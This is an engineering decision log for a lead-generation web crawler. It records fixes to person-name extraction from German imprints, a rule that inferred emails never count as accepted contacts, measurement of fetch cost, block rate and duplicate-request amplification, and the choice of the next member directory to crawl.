**Two of my own rules had to be corrected while building this.** Treating a
single letter as the article "a" rejected "David A. Yovanno" and "David A.
Steinberg" — real people with middle initials. And the bare-Partner rule
rejected "Founder & Active Partner", a real title, until it also consulted the
ownership vocabulary.

Measured scope: five candidates rejected corpus-wide, **all five page
furniture**, zero real buyers lost. Four organizations return to zero buyers,
and each had only a fabricated one.

## D-076 — The imprint officer path trusted whatever name it was handed

**Decision.** `_officer_to_candidate` validates the name, rejects prose, and
requires the name to appear in the text its role label was read from.

**Why.** Found only by running the re-measurement: "Externe Links" and "Sitz der
Gesellschaft" came back after `reads_as_prose` was added, **through a different
code path**. The DOM extractor was guarded; the imprint reader was not, and it
had no name validation at all.

The third guard is the structural one and the reason this is not a blacklist:

> the officer's name must appear in its own context snippet.

When the imprint reader picks up a nearby heading instead of the officer, the
name it returns is absent from the text it claims to come from. Verified:
"Externe Links" does not appear in `"Vertreten durch den Geschäftsführer: Olaf
Lassalle"`, and Olaf Lassalle does.

**The lesson is about scope, not German.** A guard added to one extraction path
does not protect the others, and the only way I found this was by re-running the
measurement rather than trusting the unit tests that had just gone green.

## D-077 — "Partner" alone is a job; "AWS Partner" is not

**Decision.** The commercial-partner rule applies only when another word
qualifies "Partner".

**Why.** The rule as first written rejected **"Partner"** on its own, which is
Imogen Woodham's actual title at WOOD&HAM. Caught by checking every stored
person and title against the new rules before trusting them — a check worth
making routine, since it takes seconds and this round's rules touched names in
four separate code paths.

The distinction is what qualifies the word: "AWS Partner" and "Stripe Partner
ecosystem" name a company's relationship, "Partner" and "Managing Partner" name
a person's job.

**Verified: zero stored people or titles are rejected by the final rules.**

## D-078 — Independent review found my fixes were deleting real buyers

**Decision.** Three critical defects in this round's own fixes, all found by
independent review, all verified before fixing.

**Why each one matters more than the bug it replaced:**

**The `of` guard was inverted.** I asked "is this tail a known function?" and
treated everything unrecognised as an employer — and a non-None return *deletes
the candidate*. Measured over 8 role prefixes × 40 real business functions,
**312 of 320 were misread**: "Head of Sustainability", "VP of Talent
Acquisition", "Head of Supply Chain", "Director of Investor Relations". My own
comment claimed the design failed toward keeping a buyer. It failed the other
way, silently, at scale.

Now the tail must look *positively* like a company: a legal suffix, or a single
capitalised word that is not an ordinary business noun. **The cost is stated
rather than hidden** — "Founder of Globex Industries" is no longer caught,
because beyond one word "Globex Industries" and "Talent Acquisition" are the
same shape. That is one uncaught false attribution against roughly forty real
buyers the alternative destroys, and a false attribution is visible in the
export while a deletion is silent.

**The prose rule rejected German names.** `von`, `der`, `den`, `zur` are
function words *and* nobiliary particles, so **Jan van der Berg, Karl von
Habsburg and Klaus von Klitzing were all rejected** — in the language this rule
was written for. It also rejected "Mitglied der Geschäftsführung", a standard
German board title. Particles are now exempt.

**The imprint context window only looked forward.** `extract_officers` reads
names from the text *before* a label when the shape is "Max Mustermann
(Geschäftsführer)", but the context was built only from text after it — so
**every name-before-label imprint had its officer dropped**, and the last member
of a board list fell outside the truncated window. Both windows now.

**The pattern I keep repeating.** Each fix was validated against the corpus it
was fitted to, and passed. The review's summary is the accurate one: the live
corpus is the set the fixes were fitted to, and it cannot show what they break.
Checking every stored row against a new rule is necessary and **not sufficient**
— it proves no regression on data already collected, not on data not yet seen.

## D-079 — A German role noun is not a name, whatever its capitalisation

**Decision.** `reads_as_prose` rejects any phrase containing a German role or
department noun.

**Why.** Exempting name particles (D-078) to save "Karl von Habsburg" also let
**"Geschäftsführer der Studio Gong"** and **"Assistenz der Geschäftsführung"**
through — and they reached the corpus as people **with inferred email
addresses** (`a.geschaftsfuhrung@studio-gong.de`), which is the worst form this
failure takes: a fabricated person with a fabricated way to contact them.

The signal is lexical but not a blacklist of instances: a *name* never contains
"Geschäftsführung", "Assistenz", "Vorstand" or "Gesellschaft", and a German role
phrase reliably does. Verified against every stored person: four rows rejected,
all four fabricated, zero real people.

## D-080 — Two positional rules, each trading one failure for another

**Decision.** No positional rule separates an imprint heading from an officer.
`Externe Links` and `Registered Office` remain as known false positives.

**Why.** After widening the officer context window, two headings were re-admitted.
I tried a character-distance rule (still kept "Externe Links") and a word-gap
rule (dropped Dietrich Oberländer, the last member of a real four-person board).
Each fixed one case by breaking another.

The distinction is in the **markup** — an `<h2>` is not imprint text — and that
is a change to the imprint reader rather than a filter over its output.
Recording it beats approximating it: an over-fitted heuristic that drops real
board members is worse than two visible false rows.

## D-081 — A scoring discount is not a rule

**Decision.** A `pattern_inferred` address can never produce `ACCEPTED` and
never reports as `PERSON_EMAIL`.

**Why.** `s.koch@studio-gong.de` was generated from Studio Gong's observed
address pattern and shipped as an **accepted prospect with a person email**.
The acceptance path discounted it — `ACQUISITION_WEIGHT["pattern_inferred"] =
0.55` — and a discount is not a bar: on a non-catch-all domain with a strong
pattern the score still cleared `MIN_CONTACT_CONFIDENCE`.

Caught by the live invariant `inferred_address_is_not_accepted`, which exists
because this exact confusion has now happened twice. The rule the project states
is unambiguous — *never turn inferred into observed* — and the implementation
expressed it as a weight, which is a preference.

Both halves are fixed together, because they must agree: acceptance refuses an
inferred address outright, and `contactability` no longer calls it
`PERSON_EMAIL`. Reporting a guess as a way to reach somebody is the same
overclaim in a different field.

## D-082 — Page furniture is removed by markup, before the tree is a string

**Decision.** `_imprint_text` strips headings, nav, footers and asides, and
removes definition-list labels naming a registry field, before flattening.

**Why.** Two false officers survived every text-level rule. `Externe Links` sat
in a `<header>`; `Registered Office` was a label whose value was "Berlin". Once
the DOM is a string, a section title and a name are the same thing — and the two
positional heuristics tried instead each traded one failure for another (D-080).

**The narrow part matters.** The same markup class that carries registry labels
also carries *role* labels — "Managing Director & Founder-CEO" — which the
extractor matches on. Removing the class wholesale deleted Framen's real
officer. Only labels matching a registry-field vocabulary are removed.

Verified on six live imprints: every real officer preserved, including Exxeta's
three-person board and Agma's two.

## D-083 — A function is about its head noun; a company name is not

**Decision.** After "of", a multi-word tail is an employer when its **last** word
is not an ordinary business noun.

**Why.** Last round I could not separate "Globex Industries" from "Talent
Acquisition" and documented the gap rather than guess. The signal was in the
wrong place: not the phrase, the head noun. A function is *about* acquisition,
a chain, relations, an audit; a company name is about Globex, Face, McCain,
Viant.

Measured: **24 of 24 real functions preserved, 9 of 9 employers detected** —
including the multi-word cases the previous round explicitly could not catch. A
company whose name contains function words is still caught by its legal suffix
("Data Science Ltd", "Supply Chain GmbH").

Three live buyers are now correctly flagged that the old rule missed.

## D-084 — The acquisition-priority score, and what it cannot yet prove

**Decision.** A separate score — not ICP, not contactability, not completeness —
ranking organizations by likely people-richness. It decides what to crawl next
and nothing about acceptance.

Weights, ordered by measured separation and rounded to fives:

| Signal | Weight | Measured |
|---|---:|---|
| per-person URL | +40 | 3.9× buyers/org |
| founder or owner visible | +25 | 4.6× buyers/org |
| people/team page | +20 | 1.7× |
| company contact published | +15 | 154 of 155 useful prospects |
| statutory imprint | +10 | 2.4× |
| more than one registered domain | **−20** | **0 direct contacts across 11 orgs** |

Backtested across 143 organizations the bands are monotonic — 3.25, 2.32, 1.10,
0.25 useful per organization — with all 10 direct contacts in the top two.

**The limitation is recorded because it decides the next experiment.** Band A
has 8.8 URLs fetched against band D's 1.4, so part of what the score measures is
"we already looked here", and per-URL efficiency is *not* monotonic — band B
beats band A. Three of the six signals are pre-crawl; three are not. The score
ranks the existing corpus well and **its pre-crawl value is unproven**, which is
precisely what the proposed pilot tests.

**The negative signal is the one worth keeping.** Multi-domain organizations
produce *more* buyers (2.64/org) and **zero** reachable people. Optimising buyer
count would have selected for exactly the shape that has never produced a
prospect, and every false attribution in the BVDW cohort came from one.

## D-085 — There is no zero-cost source of SMB employee counts

**Decision.** Company size stays unknown. The priority score is built without it.

**Why.** Re-measured on a larger corpus, and the answer is the same as D-038.
`numberOfEmployees` appears in JSON-LD on **3 of 93** organizations. Scanning 122
company-owned documents for headcount phrasing produced **13 matches, of which
two or three are real**: Redgate's "200,000 people" are users, Staffbase's
"30,000+ employees" belong to a customer, Impact's "30 employees" is a bio about
a former employer, Monzo's "250 people" is a promotion.

The remaining candidate is the German *Bundesanzeiger*, which publishes filed
annual accounts including an average employee count. Free to read, unevaluated,
and it would need its own bounded experiment.

Recorded as a limitation rather than worked around: the score uses buyer density
and people-richness as observable proxies instead of inventing a headcount.

## D-086 — The acquisition audit measured cost per distinct URL, which was wrong by 4×

**Decision.** Acquisition cost is measured per **fetch**, and — where the question
is politeness or block risk — per **HTTP request from `host_health`**. Never per
distinct URL. All prior per-request figures in this repository are restated.

**Why.** `ACQUISITION_RATE_AUDIT.md` first divided outcomes by 416 distinct
attributed URLs, producing 0.0240 accepted/request and 0.3726 useful/request. The
system had performed **1,698 fetches**, so the true figures are **0.0059** and
**0.0913** — every request figure was inflated 4.08×.

This was not cosmetic. It produced a **false feasibility verdict**: the audit
concluded the useful-prospect target needed "186 requests/hour, which this
infrastructure already exceeded." On the fetch basis it needs **761/hour, 3.8×
above any rate ever sustained**. It also **inverted the source ranking** —
`operator_list` appeared best at 0.1111 acc/req but its organizations were fetched
330 times for 45 URLs, so on fetches `imprint_scale_de` (0.5631 useful/fetch)
beats it (0.0545) by 10×.

A denominator that counts only what succeeded is not a cost measure.

## D-087 — `raw_documents` cannot measure block rate; `host_health` is the only valid source

**Decision.** Block rate, ban count and request volume are read from
`host_health`. The corrected baseline is **0.51%**, not 0.2%.

**Why.** `raw_documents` stores only successful fetches, so a block leaves no row.
Measuring blocking from it is survivorship bias by construction. `host_health`
records **18,398 requests, 94 blocks, 137 failures**, and **5 permanently banned
hosts** (`www.kernpunkt.de`, `personio.de`, `bitmovin.com`, `legal.jimdo.com`,
`www.madebymany.com`, each after 5 consecutive 403/429s). **28 blocked hosts left
no stored document at all** and were invisible to the original count.

The claim "the system is not being blocked" was half true: it is mostly not
asking, but where it asks it is blocked, and it has already lost 5 hosts.

## D-088 — An empty job queue is not evidence that the scheduler is healthy

**Decision.** Queue depth alone never answers "is the scheduler the bottleneck?"
Intake cadence must be measured alongside it.

**Why.** The audit read "0 pending jobs" as exoneration and answered "No" to the
scheduler question, while its own text said "starved, not saturated" — naming the
failure it then dismissed. An empty queue is equally the signature of a queue that
is never fed. The evidence for starvation was in the `sources` table:
`source.discover` ran **3 times in 7.25 days, all on one day**; organizations were
created on **3 distinct days**; and `dba_directory` recorded
`records_seen=607, organizations_created=50` under a hard `"limit": 50` —
discarding 92% of what it had already found.

## D-089 — The Studio Gong result does not generalise; the title gate is a minority constraint

**Decision.** The title-anchored extractor is a real defect but is **not** the
primary cause of low prospect yield. Intake starvation (D-088) is.

**Why.** The audit generalised one company into a corpus-wide root cause. The
database refuses it. All **21** strictly person-shaped unattached addresses belong
to **Studio Gong alone** — no other organization contributes one. Of **68**
organizations whose team/about pages are already stored, **50 (74%) hold zero
non-role emails**; only 5 hold more than two. Studio Gong's 27 is the maximum of
the distribution, ~3× the next largest.

The remainder of the "29 person-shaped" addresses were role accounts the
`is_role_account` classifier failed to flag (`investor.relations`,
`corporate.secretariat`, `bewerbung`, `presse`). Genuine person-shaped non-Gong
addresses number about **7**.

A further contradiction of the proposed mechanism: the claim was that statutory
officers rarely publish direct emails, yet **all four Studio Gong Managing
Directors have person-linked emails**, and three of the ten system-wide accepted
prospects are exactly those officers.

The finding stands as a *local* one — 16 of 23 addresses (70%) pair to a named
person in one DOM card, and Florian Schwantes, *Sales-Manager New Business*, was
discarded — but a 70% pair rate on the distribution maximum is not a corpus rate.

## D-090 — 42.8× request amplification, previously dismissed as benign

**Decision.** Recorded as an open defect. Nothing is scaled until it is diagnosed.

**Why.** The audit reported a 3.95× refetch ratio from `raw_documents` and
dismissed it as cross-stage re-reads without evidence. `host_health` shows
**18,398 requests against 430 distinct URLs — 42.8×**. At the intake volumes the
audit contemplates (~18,000 fetches/day) this becomes ~770,000 HTTP requests/day,
which would ban us broadly. Five hosts are already banned.

## D-091 — Amplification was duplicate job execution, not an impolite crawler

**Decision.** A recent-success cache (6h TTL) sits in `fetch()`, the one place
every caller goes through. `max_age=None` opts out where freshness is the
question being asked.

**Why.** 18,398 HTTP requests produced 430 distinct URLs. The fetch layer itself
was correct — one politeness slot per real request, at two call sites. The waste
was above it: the dedup index covers `status='pending'` only, so a *completed*
job never blocks an identical successor. `buyer.discover` ran **10–12 times** for
25 organizations, five minutes apart in places, re-fetching pages whose content
could not have changed. 610 redundant runs across the three network-producing
handlers.

The second cause was structural: 95 apex hosts spent **3,442 requests and stored
zero documents**, because each 301s to `www.` and documents are keyed by *final*
URL. Two hostnames for one site meant two politeness budgets, two robots fetches
and two ban states.

Not fixed by changing dedup semantics: a completed job's inputs may genuinely
have changed, and narrowing the index to `pending` was a deliberate earlier
decision (D-046). Caching the *fetch* keeps job semantics intact while removing
the cost.

## D-092 — Intake was starved by configuration, not by supply

**Decision.** `limit` is a per-run ramp budget, not a ceiling. A persistent
cursor in `Source.config` makes each run take the next window. A
`maintenance.source_intake` sweep runs every 2 hours.

**Why.** `source.discover` ran **3 times in 7.25 days, all on one day**.
Organizations were created on **3 distinct days**. `dba_directory` had seen 607
records and created 50 under a hard `"limit": 50` — 92% discarded and still
sitting there. Five of six sources were hand-typed domain lists.

Measured after the change: the sweep walked the remaining backlog to 299/299
**with no manual intervention**, adding 99 organizations and 5 accepted prospects
at 4.14× amplification.

## D-093 — HTML entities must be decoded at extraction, not tolerated downstream

**Decision.** `_clean()` calls `html.unescape` before collapsing whitespace.

**Why.** selectolax resolves entities in element text but not in attribute
values, so a role read from an `alt` or `title` attribute shipped literally:
"President, Global Supply Chain &amp; Procurement" reached a stored prospect and
tripped the `a_title_is_not_prose` invariant. One choke point, so every extracted
value is covered rather than the one field that happened to be noticed.

## D-094 — A metric computed over a deduplicating table cannot measure duplication

**Decision.** The amplification guard measures `host_health.total_requests`
deltas against periodic snapshots in `system_metrics`. It never counts rows in
`raw_documents`.

**Why.** This is the most serious defect of the phase, and independent review
found it after I had shipped it.

The first guard divided rows in `raw_documents` by distinct URLs in the same
table. But `store_fetch_result` deduplicates on `(url_sha256, content_sha256)`
and bumps `fetch_count` instead of inserting — so **re-fetching one URL fifty
times creates one row**. The ratio was pinned near 1.0 *by construction*. It
reported "safe" at a real 23×, and reported "safe" in a test that simulated a
10,000× crawler. It was also blind by definition to the largest waste category:
298 hosts spent 5,260 requests and stored no document at all, contributing to
neither numerator nor denominator.

**My own test encoded the correct expectation and failed.** I had written down
the right requirement and shipped an implementation that did not meet it —
which is the same failure mode as D-081 ("a scoring discount is not a rule"),
one layer up: *a metric that cannot fail is not a guard.*

A lifetime ratio is also wrong, in the opposite direction: `host_health` counters
are cumulative and can never be worked off, so the 18,398 pre-fix requests would
block intake forever. The guard now judges a window, and falls back to the
lifetime figure only when no snapshot exists — failing closed, because with no
delta to judge, guessing "safe" is how a broken crawler gets scaled.

## D-095 — A number equal to the switchboard is not a person's phone, whenever it is learned

**Decision.** A person's phone is rejected when it equals the organization's, and
any person phone that later proves to be the switchboard is cleared.

**Why.** Found live by the invariant suite after the ramps: Anna Ball, Client
Services Director, carried `+441179106050` — byte-identical to her employer's
switchboard. Structured person data (JSON-LD) prints the company number inside
the person's block, and it was stored without comparison. Shipping it means
shipping "call reception and ask for Anna" as a direct line, which is the exact
overclaim the contact model exists to prevent, and the same defect class the
project already fixed once for company-wide numbers.

Rejecting at the assignment point is not sufficient on its own: buyer discovery
reads structured person data *before* `_store_contact_details` chooses the
organization's number, so a person's phone can predate knowledge of the
switchboard. Clearing retroactively is what makes the ordering irrelevant.

## D-096 — A positional cursor cannot survive a directory that changes

**Decision.** Resume by *content*: `cursor_mark` stores the sort key of the last
record handed over, and a run takes everything ranking after it. The positional
`cursor` is retained for reporting and the exhaustion check only.

**Why.** The order is `sha256(domain)` — stable per domain, but the cursor was an
*index* into the filtered list. Remove one member that sorts early and every
later member shifts down one position, so a resume at index N skips exactly one
member, permanently and silently. Additions shift the other way and re-process.
With 299 live members and a directory that is edited by its association, drift is
a matter of when, not if.

A content mark is immune because it asks "what comes after this domain's rank?"
rather than "what is at slot N?" — a question whose answer does not depend on how
many rows precede it.

Backfill deliberately skipped for `dba_directory`: only 98 of its 299 members
produced a prospect, so a mark derived from those would re-yield the 201 that
were ingested without one. Its positional cursor is accurate for the run that
produced it, and marks populate naturally from the next source onward.

## D-097 — `enqueue` cannot report whether it deduplicated

**Decision.** The intake sweep checks explicitly for an outstanding
`source.discover` before enqueuing, rather than inferring it from `enqueue`'s
return value.

**Why.** Two defects with one cause, both found by tests written to reproduce
them.

`enqueue` uses `ON CONFLICT DO UPDATE`, which returns the **existing** row's id,
not `None` — so `if enqueue(...) is not None` counted a deduplicated job as newly
enqueued. Every sweep reported work it had not created.

Worse, the partial unique index covers `status='pending'` only (D-046). A
`source.discover` running longer than the 2-hour sweep interval is `running`, so
its key suppresses nothing and the next sweep enqueues a concurrent twin. Both
walk the same window and re-fetch every member — the amplification root cause
reappearing one layer up, in the code written to prevent it.

Not fixed by widening the index: dedup-against-pending is deliberate, and a
completed job's inputs may genuinely have changed. The sweep is the right place
to ask "is this source already being worked?"

## D-098 — Intake had no metric, which is why starvation was invisible

**Decision.** `python -m app.cli intake` reports NEW ORGANIZATIONS / DAY and NEW
ORGANIZATIONS / SOURCE with their buyer and accepted yield.

**Why.** The original failure looked healthy from every angle that was measured:
0 pending jobs, 0.2% block rate, tests passing. Nothing counted organizations
entering the pipeline, so nothing could show that discovery had run three times
in 7.25 days. The first run of the new metric makes it plain — 13, 30, 100, then
**249** in a day — and shows `dba_directory` is now the top-yielding source at 18
accepted from 98 productive organizations.

A queue depth of zero means "starved" or "keeping up"; only an intake rate
distinguishes them.

## D-099 — A second directory is configuration, not a second parser

**Decision.** `parse_directory` takes a `selectors` mapping. Only
block/name/website/region vary between directories; `mailto:`, `tel:` and Google
Maps links stay hardcoded because those are web conventions, not house style.

**Why.** The parser was written against the DBA's `.directory-member` markup.
Every additional association would otherwise mean a forked parser, and five
forked parsers are five places for the same defect to hide. Selectors in
`Source.config` keep one tested code path.

The default selector set is the DBA's, so adding configurability changed no
existing behaviour — asserted by a test that parses the DBA fixture with no
selectors, and by another that shows the declared selectors genuinely do *not*
match DBA markup, so the configuration is what selects rather than something
incidental.

## D-100 — BVDW is the next source, on 512 verified-new domains at one fetch

**Decision.** One source class is piloted next: BVDW's member directory. IPA,
eco, Verband der Agenturen and ASW are documented, ranked and left unimplemented.

**Why.** Verified rather than assumed: fetching `bvdw.org/mitglieder/` with the
crawler's own user agent returns HTTP 200 and **562 member domains in raw
server-rendered HTML**, `robots.txt` is `Disallow:` (blank), and diffing against
all 337 domains already held leaves **512 genuinely new organizations**.

It is the cheapest discovery in the candidate set by a wide margin — one fetch
for 562 members, where IPA (237), eco (948), Verband der Agenturen (40) and ASW
(28) each need a profile-page hop per member before crawling begins.

It is also the only candidate whose economics are already measured: the earlier
50-member pilot is `imprint_scale_de`, at **2.80 buyers/org and 2.66 useful/org**
— the densest class in the corpus. German sources measure best because §5 TMG
obliges commercial sites to publish their Geschäftsführer with contact details.

Recorded honestly alongside: BVDW's *unfiltered* membership previously measured
0.42 useful/request against the high band's 0.77. The source is good; the
selection was not, which is what the acquisition-priority score (D-084) is for.

**The methodological lesson from the search.** GWA looked server-rendered under
an AI fetch tool and is in fact an Alpine.js/Solr shell that returns no member
list to plain HTTP. Four further candidates (DMA, PRCA, techUK, DDV) are
Cloudflare-gated, 403, JS-only, or disallow ClaudeBot by name. **A candidate is
verified only by the same fetch the crawler actually makes** — anything else
measures the tool, not the source.

## D-101 — The reaper keeps the attempt limit too

**Decision.** A job whose lease expires on its last allowed attempt becomes
`dead`. Any other expired job goes back to the queue as before.

**Why.** Attempts were checked only in `fail()`, which runs in a living worker.
A job that kills its worker never gets there: its lease expired, the reaper put
it back, and it could kill the next worker without end. Found while writing the
project up, not in production.

**Trade-off.** A job interrupted by restarts on every attempt is given up too.
It stays in the table and can be retried by hand.

## D-102 — One function spends searches

**Decision.** Every web search goes through `company_search.ask`, which reuses
answers for 30 days, refuses past the monthly limit, and records what was spent.

**Why.** A brief without websites, and the optional LinkedIn link finder, called
the search service directly. Their searches were missing from the monthly count,
so the 80% stop for automatic work could come too late.

**Trade-off.** A repeated question within 30 days gets the older answer. A brief
that finds the month used up now fails and says so, instead of finding nothing.
